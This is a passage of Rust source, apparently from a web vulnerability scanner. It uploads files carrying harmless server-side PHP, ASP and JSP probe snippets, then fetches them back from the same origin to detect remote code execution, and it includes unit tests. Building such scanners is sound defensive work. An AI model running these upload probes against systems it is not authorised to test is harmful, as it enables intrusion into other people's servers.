            let body = &body[..body.len().min(max_body_bytes)];

            for stored in stored_file_urls(endpoint, &filename, location.as_deref(), body) {
                let Ok(fetched) = client.get(stored.clone()).send().await else {
                    continue;
                };
                let status = fetched.status().as_u16();
                if !fetched.status().is_success() {
                    continue;
                }
                let headers = fetched.headers().clone();
                let served = fetched.text().await.unwrap_or_default();
                let served = &served[..served.len().min(max_body_bytes)];
                let (severity, evidence) = if served.contains(UPLOAD_EXECUTION_PROOF) {
                    (
                        "critical",
                        format!("Uploaded {ext} file '{filename}' is served from {stored} and was executed: it printed '{UPLOAD_EXECUTION_PROOF}', which only the server-side code computes. Remote code execution."),
                    )
                } else if served.contains(content) {
                    (
                        "medium",
                        format!("Uploaded {ext} file '{filename}' is stored with its executable extension and served back from {stored}. It did not execute here, but a server configured to run .{ext} files would execute it."),
                    )
                } else {
                    continue;
                };
                findings.push(ScanFinding {
                    oob_token: None,
                    id: rule.id.clone(),
                    title: rule.title.clone(),
                    severity: severity.to_string(),
                    confidence: "high".to_string(),
                    url: endpoint.to_string(),
                    parameter: Some(format!("file={filename}")),
                    location: endpoint.path().to_string(),
                    evidence,
                    remediation: rule.remediation.clone(),
                    references: rule.references.clone(),
                    evidence_request: Some(format!(
                        "POST {endpoint}\nContent-Type: multipart/form-data\n\nfile={filename}\n{}\n\nGET {stored}",
                        sample(content, 500)
                    )),
                    evidence_response: Some(format_probe_response(status, &headers, served, 2000)),
                });
                return findings;
            }
        }
    }

    findings
}

const UPLOAD_EXECUTION_PROOF: &str = "rs_upload_42";

/// Code whose output (`rs_upload_42`) is computed at run time, so the stored
/// source served back as text never contains the proof.
const UPLOAD_PROBES: &[(&str, &str)] = &[
    ("php", "<?php echo 'rs_up'.'load_'.(6*7); ?>"),
    ("php5", "<?php echo 'rs_up'.'load_'.(6*7); ?>"),
    ("phtml", "<?php echo 'rs_up'.'load_'.(6*7); ?>"),
    ("asp", "<% Response.Write(\"rs_up\" & \"load_\" & (6*7)) %>"),
    ("jsp", "<%= \"rs_up\" + \"load_\" + (6*7) %>"),
];

/// Where the upload response says the file now lives: a `Location` header or
/// any path in the body that ends with the uploaded file name.
fn stored_file_urls(endpoint: &Url, filename: &str, location: Option<&str>, body: &str) -> Vec<Url> {
    let mut candidates: Vec<String> = location.into_iter().map(str::to_string).collect();
    let mut rest = body;
    while let Some(idx) = rest.find(filename) {
        let end = idx + filename.len();
        let start = rest[..idx]
            .rfind(|c: char| c.is_whitespace() || matches!(c, '"' | '\'' | '<' | '>' | '(' | '='))
            .map_or(0, |i| i + 1);
        candidates.push(rest[start..end].to_string());
        rest = &rest[end..];
    }
    let mut urls: Vec<Url> = candidates
        .iter()
        .filter_map(|c| endpoint.join(c).ok())
        .filter(|u| same_origin(u, endpoint) && u.path().ends_with(filename))
        .collect();
    urls.dedup();
    urls
}

#[cfg(test)]
mod upload_tests {
    use super::*;

    #[test]
    fn upload_source_never_contains_its_execution_proof() {
        for (ext, content) in UPLOAD_PROBES {
            assert!(!content.contains(UPLOAD_EXECUTION_PROOF), "{ext}");
        }
    }

    #[test]
    fn stored_url_comes_from_the_response_not_a_guess() {
        let endpoint = Url::parse("http://shop.test/upload").unwrap();
        let found = stored_file_urls(&endpoint, "rsab12cd34.php", None, r#"<a href="/uploads/rsab12cd34.php">file</a>"#);
        assert_eq!(found, vec![Url::parse("http://shop.test/uploads/rsab12cd34.php").unwrap()]);

        let redirected = stored_file_urls(&endpoint, "rsab12cd34.php", Some("/files/rsab12cd34.php"), "");
        assert_eq!(redirected, vec![Url::parse("http://shop.test/files/rsab12cd34.php").unwrap()]);

        let nav_only = stored_file_urls(&endpoint, "rsab12cd34.php", None, r#"<a href="/upload">Upload</a> Stored as 9f2e.bin"#);
        assert!(nav_only.is_empty());

        let offsite = stored_file_urls(&endpoint, "rsab12cd34.php", None, "https://cdn.other.test/rsab12cd34.php");
        assert!(offsite.is_empty());
    }
}
